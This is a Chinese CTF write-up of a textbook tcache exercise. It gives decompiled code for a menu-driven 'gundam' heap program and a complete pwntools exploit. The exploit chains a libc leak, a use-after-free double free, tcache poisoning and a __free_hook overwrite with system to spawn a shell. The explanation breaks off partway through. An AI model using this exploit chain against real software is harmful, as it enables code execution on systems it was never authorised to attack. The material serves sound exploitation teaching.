

> [!CAUTION]
> 这个是《CTF竞赛权威指南(Pwn篇)》书籍中讲解tcache时的例题
> 
> 知识点涵盖：
> 1，unsorted bin libc泄露
> 2，UAF
> 3，tcache poisoning（tcache投毒）
> 4，堆——任意写
> 5，hook劫持



---

# 程序结构：

## 主函数

![Pasted image 20261009194959.png](<../content/binary/pwn新学习方案知识库/图片/Pasted image 20261009194959.png>)

```c
void __fastcall __noreturn main(__int64 a1, char **a2, char **a3)
{
  char buf[10]; // [rsp+Eh] [rbp-12h] BYREF
  unsigned __int64 v4; // [rsp+18h] [rbp-8h]

  v4 = __readfsqword(0x28u);
  sub_1022(a1, a2, a3);
  while ( 1 )
  {
    sub_AEA();
    read(0, buf, 8uLL);
    switch ( atoi(buf) )
    {
      case 1:
        sub_B7D();
        break;
      case 2:
        sub_EF4();
        break;
      case 3:
        sub_D32();
        break;
      case 4:
        sub_E22();
        break;
      case 5:
        puts("Exit....");
        exit(0);
      default:
        puts("Invalid choice");
        break;
    }
  }
}
```

## 结构体创建函数

```c
__int64 sub_B7D()
{
  unsigned int v1; // [rsp+0h] [rbp-20h] BYREF
  unsigned int i; // [rsp+4h] [rbp-1Ch]
  void *s; // [rsp+8h] [rbp-18h]
  void *buf; // [rsp+10h] [rbp-10h]
  unsigned __int64 v5; // [rsp+18h] [rbp-8h]

  v5 = __readfsqword(0x28u);
  s = 0LL;
  buf = 0LL;
  if ( (unsigned int)dword_20208C <= 8 )
  {
    s = malloc(0x28uLL);
    memset(s, 0, 0x28uLL);
    buf = malloc(0x100uLL);
    if ( !buf )
    {
      puts("error !");
      exit(-1);
    }
    printf("The name of gundam :");
    read(0, buf, 0x100uLL);
    *((_QWORD *)s + 1) = buf;
    printf("The type of the gundam :");
    __isoc99_scanf("%d", &v1);
    if ( v1 >= 3 )
    {
      puts("Invalid.");
      exit(0);
    }
    strcpy((char *)s + 16, &aFreedom[20 * v1]);
    *(_DWORD *)s = 1;
    for ( i = 0; i <= 8; ++i )
    {
      if ( !qword_2020A0[i] )
      {
        qword_2020A0[i] = s;
        break;
      }
    }
    ++dword_20208C;
  }
  return 0LL;
}
```


## 结构体访问函数

```c
__int64 sub_EF4()
{
  unsigned int i; // [rsp+4h] [rbp-Ch]

  if ( dword_20208C )
  {
    for ( i = 0; i <= 8; ++i )
    {
      if ( qword_2020A0[i] && *(_DWORD *)qword_2020A0[i] )
      {
        printf("\nGundam[%u] :%s", i, *(const char **)(qword_2020A0[i] + 8LL));
        printf("Type[%u] :%s\n", i, (const char *)(qword_2020A0[i] + 16LL));
      }
    }
  }
  else
  {
    puts("No gundam produced!");
  }
  return 0LL;
}
```


## 结构体销毁函数

```python
__int64 sub_D32()
{
  unsigned int v1; // [rsp+4h] [rbp-Ch] BYREF
  unsigned __int64 v2; // [rsp+8h] [rbp-8h]

  v2 = __readfsqword(0x28u);
  if ( dword_20208C )
  {
    printf("Which gundam do you want to Destory:");
    __isoc99_scanf("%d", &v1);
    if ( v1 > 8 || !qword_2020A0[v1] )
    {
      puts("Invalid choice");
      return 0LL;
    }
    *(_DWORD *)qword_2020A0[v1] = 0;
    free(*(void **)(qword_2020A0[v1] + 8LL));
  }
  else
  {
    puts("No gundam");
  }
  return 0LL;
}
```


## 完全释放函数

```c
unsigned __int64 sub_E22()
{
  unsigned int i; // [rsp+4h] [rbp-Ch]
  unsigned __int64 v2; // [rsp+8h] [rbp-8h]

  v2 = __readfsqword(0x28u);
  for ( i = 0; i <= 8; ++i )
  {
    if ( qword_2020A0[i] && !*(_DWORD *)qword_2020A0[i] )
    {
      free((void *)qword_2020A0[i]);
      qword_2020A0[i] = 0LL;
      --dword_20208C;
    }
  }
  puts("Done!");
  return __readfsqword(0x28u) ^ v2;
}
```

## 结构分析

- 通过逆向分析，可以得知gundam的结构体如下：

```c
struct gundam{
	uint32_t flag;
	char *name;
	char type[24];
}gundam;
struct gundam *factory[9]
```

这是一个堆的布局，仅供参考

![Pasted image 20261010162526.png](<../content/binary/pwn新学习方案知识库/图片/Pasted image 20261010162526.png>)

包含一个结构体，命名为gundam,一个指向该结构体的指针factory。实际上在建立gundam的过程中，有两次malloc过程：

## 两次malloc过程

```c
s = malloc(0x28)  #1
buf = malloc(0x100uLL); #2
```

语句#1申请0x28字节的堆内存，用于创建结构体gundam(factory指针指向该结构体)。  
语句#2申请0x100uLL字节的内存，用于保存gundam的name，返回地址buf指向该chunk的用户数据部分。  



---
# exp思路pwn

## exp:

```python
from pwn import *

context.log_level='debug'
context.arch='amd64'
context.os='linux'

p=process('./d')
e=ELF('./d')
# p=remote('nc1.ctfplus.cn', 26809)

libc=ELF('./libc226/libc.so.6')
def build(name,tp):
    p.send('1\n')
    p.recvuntil('The name of gundam :')
    p.send(name)
    p.recvuntil('The type of the gundam :')
    p.send(str(tp)+'\n')
    p.recvuntil('choice : ')

def visit():
    p.send('2\n')
    data=p.recvuntil('1 . ')
    p.recvuntil('choice : ')
    return data

def destory(idx,wait=True):
    p.send('3\n')
    p.recvuntil('Which gundam do you want to Destory:')
    p.send(str(idx)+'\n')
    if wait:
        p.recvuntil('choice : ')

def blow_up():
    p.send('4\n')
    p.recvuntil('choice : ')

def pwnit():
    for i in range(9):
        build('a',1)
    for i in range(8):
        destory(i)#free 8 * 0x100 chunk
    blow_up()#free 9 * 0x28
    build('a',1)# 0x28-fastbin 0x300-tcache     #0

    for i in range(3):
        build('a',1) #3*28 - tcache 3*0x300-tcache   #1 2 3

    data=visit()
    t1=data.index(b"[0] :")+5
    heap=u64(data[t1:t1+6]+b'\x00\x00')-0x861

    heap_libc=heap+0xb50

    destory(0) #0x300 tcache
    destory(0)  #double free  #0x300 tcache

    build(p64(heap_libc),1) #4
    build('a',1) #5
    build('a',1) #6 point to heap_libc


    data=visit()
    t2=data.index(b"[6] :")+5
    libc_leak=u64(data[t2:t2+6]+b'\x00\x00')

    base=libc_leak-0x3DAC61

    free_hook=base+libc.symbols['__free_hook']
    system=base+libc.symbols['system']

#    print(hex(heap))
#    print(hex(bap.send))

    destory(2)
    blow_up()

    destory(1)
    destory(1)

    build(p64(free_hook),1)#0
    build('/bin/sh',1)#1
    build(p64(system),1)#2

    destory(0,False)

    p.interactive()

pwnit()

```

## 第一步：

![Pasted image 20261010161328.png](<../content/binary/pwn新学习方案知识库/图片/Pasted image 20261010161328.png>)

- 一共申请了九个堆

![Pasted image 20261010161433.png](<../content/binary/pwn新学习方案知识库/图片/Pasted image 20261010161433.png>)

接着释放八个堆，由于释放函数只是对gundam结构体的自定义标志位进行置零以及释放内容区域的堆块，所以如下：

![Pasted image 20261010161708.png](<../content/binary/pwn新学习方案知识库/图片/Pasted image 20261010161708.png>)

而超出7就会进入unsorted bin

![Pasted image 20261010161736.png](<../content/binary/pwn新学习方案知识库/图片/Pasted image 20261010161736.png>)

接着将释放的全部清除

![Pasted image 20261010162041.png](<../content/binary/pwn新学习方案知识库/图片/Pasted image 20261010162041.png>)

![Pasted image 20261010162126.png](<../content/binary/pwn新学习方案知识库/图片/Pasted image 20261010162126.png>)

前七个都理所应当的进去了tcachebins，而后面的则是进入fastbin，此时仍有一个堆存在

然后又申请了一个堆

![Pasted image 20261010162320.png](<../content/binary/pwn新学习方案知识库/图片/Pasted image 20261010162320.png>)

接着访问结构体
`data=visit()`

![Pasted image 20261010162949.png](<../content/binary/pwn新学习方案知识库/图片/Pasted image 20261010162949.png>)

```text
b'\nGundam[0] :a\xf8\x87\xac,V      Type[0] :Strike Freedom\n\n
Gundam[1] :a\xf7\x87\xac,V      Type[1] :Strike Freedom\n\n
Gundam[2] :a\xf6\x87\xac,V     Type[2] :Strike Freedom\n\n
Gundam[3] :a\xf5\x87\xac,V    Type[3] :Strike Freedom\n\n
Gundam[8] :a       Type[8] :Strike Freedom\n\n1 . '
```

